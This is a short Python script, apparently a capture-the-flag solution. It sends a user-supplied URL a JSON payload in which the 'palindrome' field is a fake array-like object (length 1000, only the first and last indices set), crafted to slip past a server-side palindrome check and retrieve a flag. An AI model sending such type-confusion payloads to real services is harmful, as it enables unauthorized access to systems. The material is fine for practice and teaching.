#!/usr/bin/env python3

from pwn import *
import requests
import time

# Function 
def pwnFunction():
    # URL
    url = input('\n[-->] Type url: ')
    # DATA
    data_to_send = {"palindrome":{"length":"1000","0":"a","999":"a"}}
    p = log.progress("[^w^]Sending requests...")
    # POST
    r = requests.post(url, json=data_to_send)
    time.sleep(5)
    p.success()
    log.success("[+]Finish Data")
    # READ CONTENT
    print(f"Flag:\n")
    print(r.text.strip())


# MAIN
if __name__ == '__main__':
    pwnFunction()
